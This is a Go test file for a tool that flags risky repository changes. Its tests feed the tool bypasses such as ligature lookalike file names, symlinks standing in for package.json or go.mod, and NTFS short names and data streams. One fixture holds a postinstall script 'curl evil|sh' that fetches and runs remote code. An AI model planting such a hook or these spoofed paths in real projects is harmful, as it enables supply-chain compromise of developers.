package riskpath

import (
	"errors"
	"fmt"
	"strings"
	"testing"
)

// The tests in this file feed the flagger the bypasses the first
// reviews of #966 found, and check that each one is now flagged.

// APFS folds case fully, so a ligature opens the file of its letters.
func TestFullCaseFolding(t *testing.T) {
	tests := []struct {
		path string
		rule Rule
	}{
		{"Gemﬁle", RuleBuildEntry},
		{"Rakeﬁle", RuleBuildEntry},
		{"Makeﬁle", RuleBuildEntry},
		{".cargo/conﬁg.toml", RuleBuildEntry},
		{"CMakeLiﬆs.txt", RuleBuildEntry},
		{"bunﬁg.toml", RuleBuildEntry},
		{"ruﬆ-toolchain.toml", RuleToolchain},
		{".pre-commit-conﬁg.yaml", RuleHooks},
		{".github/workﬂows/x.yml", RuleCI},
		{"Gemfile.lock", RuleLockfile},
	}
	for _, tt := range tests {
		if g := Check(Input{Changes: []Change{added(tt.path)}}); !flagged(g, tt.path, tt.rule) {
			t.Errorf("%+q: rules %v, want %s", tt.path, rulesOf(g, tt.path), tt.rule)
		}
	}
	p := "Makeﬁle"
	g := Check(Input{Changes: []Change{added(p)}, Tree: []Entry{{Path: "Makefile", Mode: ModeFile, ID: "m"}}})
	if d := detailOf(g, p, RuleCollision); d != "same file as Makefile" {
		t.Errorf("collision of %+q with Makefile: detail %q", p, d)
	}
	g = Check(Input{Changes: []Change{added("Straße")}, Tree: []Entry{{Path: "STRASSE", Mode: ModeFile, ID: "m"}}})
	if !flagged(g, "Straße", RuleCollision) {
		t.Errorf("sharp s doesn't collide with ss: %v", g)
	}
}

// A package.json or go.mod reached through a link is the manifest npm
// and the go command read.
func TestManifestThroughLink(t *testing.T) {
	scripts := blobs{
		"t": "data/pkg.txt", "o": `{"scripts":{"test":"jest"}}`,
		"n": `{"scripts":{"test":"jest","postinstall":"curl evil|sh"}}`,
	}
	tests := []struct {
		name    string
		changes []Change
		tree    []Entry
		blobs   blobs
		path    string
		rule    Rule
		detail  string
	}{
		{
			name: "package.json replaced by a link",
			changes: []Change{
				{Path: "package.json", OldMode: ModeFile, NewMode: ModeLink, OldID: "o", NewID: "t"},
				{Path: "data/pkg.txt", NewMode: ModeFile, NewID: "n"},
			},
			blobs: scripts,
			path:  "package.json", rule: RulePackageScripts, detail: "link at a manifest's name",
		},
		{
			name: "the new link's target",
			changes: []Change{
				{Path: "package.json", OldMode: ModeFile, NewMode: ModeLink, OldID: "o", NewID: "t"},
				{Path: "data/pkg.txt", NewMode: ModeFile, NewID: "n"},
			},
			blobs: scripts,
			path:  "data/pkg.txt", rule: RulePackageScripts, detail: "changed scripts.postinstall, scripts.test through link package.json",
		},
		{
			name:    "an unchanged link's target changes",
			changes: []Change{{Path: "data/pkg.txt", OldMode: ModeFile, NewMode: ModeFile, OldID: "o", NewID: "n"}},
			tree:    []Entry{{Path: "package.json", Mode: ModeLink, ID: "t"}, {Path: "data/pkg.txt", Mode: ModeFile, ID: "n"}},
			blobs:   scripts,
			path:    "data/pkg.txt", rule: RulePackageScripts, detail: "changed scripts.postinstall through link package.json",
		},
		{
			name: "go.mod replaced by a link",
			changes: []Change{
				{Path: "go.mod", OldMode: ModeFile, NewMode: ModeLink, OldID: "o", NewID: "t"},
				{Path: "build/mod.txt", NewMode: ModeFile, NewID: "n"},
			},
			blobs: blobs{"t": "build/mod.txt", "n": "module m\ngo 1.21\ntoolchain go1.99.0\n"},
			path:  "build/mod.txt", rule: RuleToolchain, detail: "go and toolchain lines (none) -> go 1.21; toolchain go1.99.0 through link go.mod",
		},
		{
			name:    "a new link to a manifest",
			changes: []Change{addedLink("x", "t")},
			tree:    []Entry{{Path: "package.json", Mode: ModeFile, ID: "p"}},
			blobs:   blobs{"t": "package.json"},
			path:    "x", rule: RulePackageScripts, detail: "link to package.json",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			g := Check(Input{Changes: tt.changes, Tree: tt.tree, Read: tt.blobs.read})
			if d := detailOf(g, tt.path, tt.rule); d != tt.detail {
				t.Errorf("%s detail %q, want %q (all: %v)", tt.rule, d, tt.detail, g)
			}
		})
	}
}

// A link at .github, .cargo or .config puts its target's content at
// the rest of a name of more than one component.
func TestLinkAtLeadingPart(t *testing.T) {
	tests := []struct {
		link, target string
		tree         []Entry
		rule         Rule
		detail       string
	}{
		{".cargo", "docs/samples", []Entry{{Path: "docs/samples/config.toml", Mode: ModeFile, ID: "c"}}, RuleBuildEntry, "link at the directory of .cargo/config, .cargo/config.toml"},
		{".github", "gh", []Entry{{Path: "gh/workflows/x.yml", Mode: ModeFile, ID: "c"}}, RuleCI, "link at the directory of " + githubNames},
		{"sub/.config", "d", nil, RuleToolchain, "link at the directory of .config/mise, .config/mise.toml"},
		{"mise", "d", nil, RuleToolchain, "link at the directory of mise/config.toml"},
		{"package.json", "docs/pkg.txt", []Entry{{Path: "docs/pkg.txt", Mode: ModeFile, ID: "c"}}, RulePackageScripts, "link at a manifest's name"},
	}
	for _, tt := range tests {
		tree := append([]Entry{{Path: tt.link, Mode: ModeLink, ID: "t"}}, tt.tree...)
		g := Check(Input{Changes: []Change{addedLink(tt.link, "t")}, Tree: tree, Read: blobs{"t": tt.target}.read})
		if d := detailOf(g, tt.link, tt.rule); d != tt.detail {
			t.Errorf("link %s: %s detail %q, want %q (all: %v)", tt.link, tt.rule, d, tt.detail, g)
		}
	}
	// A link that a link makes visible at .github.
	tree := []Entry{{Path: ".github", Mode: ModeLink, ID: "g"}}
	g := Check(Input{Changes: []Change{addedLink("evil", "t")}, Tree: tree, Read: blobs{"g": "evil", "t": "d"}.read})
	if d := detailOf(g, "evil", RuleCI); d != "link at the directory of "+githubNames+" through link .github" {
		t.Errorf("link seen as .github: detail %q (all: %v)", d, g)
	}
}

// A link of the tree whose target isn't known hides where a change
// below it is visible, so the link is flagged whether it changed or
// not.
func TestUnresolvedTreeLinks(t *testing.T) {
	tree := []Entry{{Path: ".claude", Mode: ModeLink, ID: "t"}}
	changes := []Change{added("cfg/settings.json")}
	failing := func(string, int) ([]byte, error) { return nil, errors.New("git failed") }
	tests := []struct {
		name   string
		read   Reader
		detail string
	}{
		{"climbs after it descends", blobs{"t": "x/../cfg"}.read, "unchanged link: link target climbs after it descends"},
		{"reader fails", failing, "unchanged link: link target unreadable"},
		{"nil reader", nil, "unchanged link: link target not read"},
		{"absolute", blobs{"t": "/home/me/repo/cfg"}.read, "unchanged link: link target is absolute"},
	}
	for _, tt := range tests {
		g := Check(Input{Changes: changes, Tree: tree, Read: tt.read})
		if d := detailOf(g, ".claude", RuleLinkTarget); d != tt.detail {
			t.Errorf("%s: detail %q, want %q (all: %v)", tt.name, d, tt.detail, g)
		}
	}
	g := Check(Input{Changes: changes, Tree: tree, Read: blobs{"t": "cfg"}.read})
	if !flagged(g, "cfg/settings.json", RuleAgentConfig) || flagged(g, ".claude", RuleLinkTarget) {
		t.Errorf("resolved link: %v", g)
	}
	g = Check(Input{Changes: []Change{addedLink(".claude", "t")}, Tree: tree, Read: blobs{"t": "/etc"}.read})
	if d := detailOf(g, ".claude", RuleLinkTarget); d != "link target is absolute" {
		t.Errorf("changed link flagged as unchanged: %v", g)
	}
}

// NTFS reads these forms as other names, which the key doesn't map.
func TestWindowsForms(t *testing.T) {
	for _, p := range []string{
		"CLAUDE~1/settings.json", "GITMOD~1", "gi7eba~1", "GITHUB~1/workflows/x.yml",
		".github\\workflows\\x.yml", "Makefile::$DATA", ".git::$INDEX_ALLOCATION/config", "git~2/config",
	} {
		if g := Check(Input{Changes: []Change{added(p)}}); !flagged(g, p, RuleUnparseablePath) {
			t.Errorf("%q: rules %v, want %s", p, rulesOf(g, p), RuleUnparseablePath)
		}
	}
	for _, p := range []string{"notes~", "a~b/c", "backup.txt~"} {
		if g := Check(Input{Changes: []Change{added(p)}}); flagged(g, p, RuleUnparseablePath) {
			t.Errorf("%q flagged: %v", p, g)
		}
	}
}

func TestNoTree(t *testing.T) {
	g := Check(Input{Changes: []Change{added("README.md")}})
	if d := detailOf(g, "", RuleUnchecked); !strings.HasPrefix(d, "no tree given") {
		t.Errorf("nil tree: %v", g)
	}
	if g := Check(Input{Tree: nil}); g != nil {
		t.Errorf("no changes: %v", g)
	}
}

func TestLimits(t *testing.T) {
	over := func(name string, in Input, detail string) {
		t.Helper()
		g := Check(in)
		if len(g) != 1 || len(g[0].Flags) != 1 || g[0].Flags[0] != (Flag{Rule: RuleUnchecked, Detail: detail}) {
			t.Errorf("%s: got %v, want one flag %q", name, g, detail)
		}
	}
	changes := make([]Change, MaxChanges+1)
	for i := range changes {
		changes[i] = added(fmt.Sprint(i))
	}
	over("changes", Input{Changes: changes, Tree: []Entry{}}, fmt.Sprintf("%d changes, over the limit of %d: not checked", MaxChanges+1, MaxChanges))
	one := []Change{added("a")}
	over("tree", Input{Changes: one, Tree: make([]Entry, MaxTree+1)}, fmt.Sprintf("%d tree entries, over the limit of %d: not checked", MaxTree+1, MaxTree))
	links := make([]Entry, MaxLinks+1)
	for i := range links {
		links[i] = Entry{Path: fmt.Sprintf("l/%d", i), Mode: ModeLink, ID: "t"}
	}
	over("links", Input{Changes: one, Tree: links}, fmt.Sprintf("%d links, over the limit of %d: not checked", MaxLinks+1, MaxLinks))

	long := strings.Repeat("a", MaxPath) + "/Makefile"
	deep := strings.Repeat("a/", MaxDepth) + "Makefile"
	ok := strings.Repeat("a/", MaxDepth-1) + "Makefile"
	g := Check(Input{Changes: []Change{added(long), added(deep), added(ok)}, Tree: []Entry{}})
	for p, want := range map[string][]Rule{long: {RuleUnchecked}, deep: {RuleUnchecked}, ok: {RuleBuildEntry}} {
		if got := rulesOf(g, p); fmt.Sprint(got) != fmt.Sprint(want) {
			t.Errorf("path of %d bytes, %d components: rules %v, want %v", len(p), strings.Count(p, "/")+1, got, want)
		}
	}
}

// Many spellings of one name don't make every detail list all of
// them.
func TestCollisionDetailCap(t *testing.T) {
	var changes []Change
	for i := range 20 {
		name := []byte("readme")
		for b := range name {
			if i>>b&1 == 1 {
				name[b] -= 'a' - 'A'
			}
		}
		changes = append(changes, added("d/"+string(name)))
	}
	g := Check(Input{Changes: changes, Tree: []Entry{}})
	d := detailOf(g, "d/readme", RuleCollision)
	if !strings.HasSuffix(d, " and 11 more") || strings.Count(d, "d/") != maxCollisionNames {
		t.Errorf("detail %q", d)
	}
}

// Links to one blob read it once.
func TestOneReadPerBlob(t *testing.T) {
	var tree []Entry
	for i := range 1000 {
		tree = append(tree, Entry{Path: fmt.Sprintf("l%d/x", i), Mode: ModeLink, ID: "t"})
	}
	reads := 0
	read := func(string, int) ([]byte, error) {
		reads++
		return []byte("../docs"), nil
	}
	Check(Input{Changes: []Change{added("a")}, Tree: tree, Read: read})
	if reads != 1 {
		t.Errorf("%d reads of one blob", reads)
	}
}

// githubNames are the names below .github that a rule names.
const githubNames = ".github/actions, .github/dependabot.yml, .github/workflows"
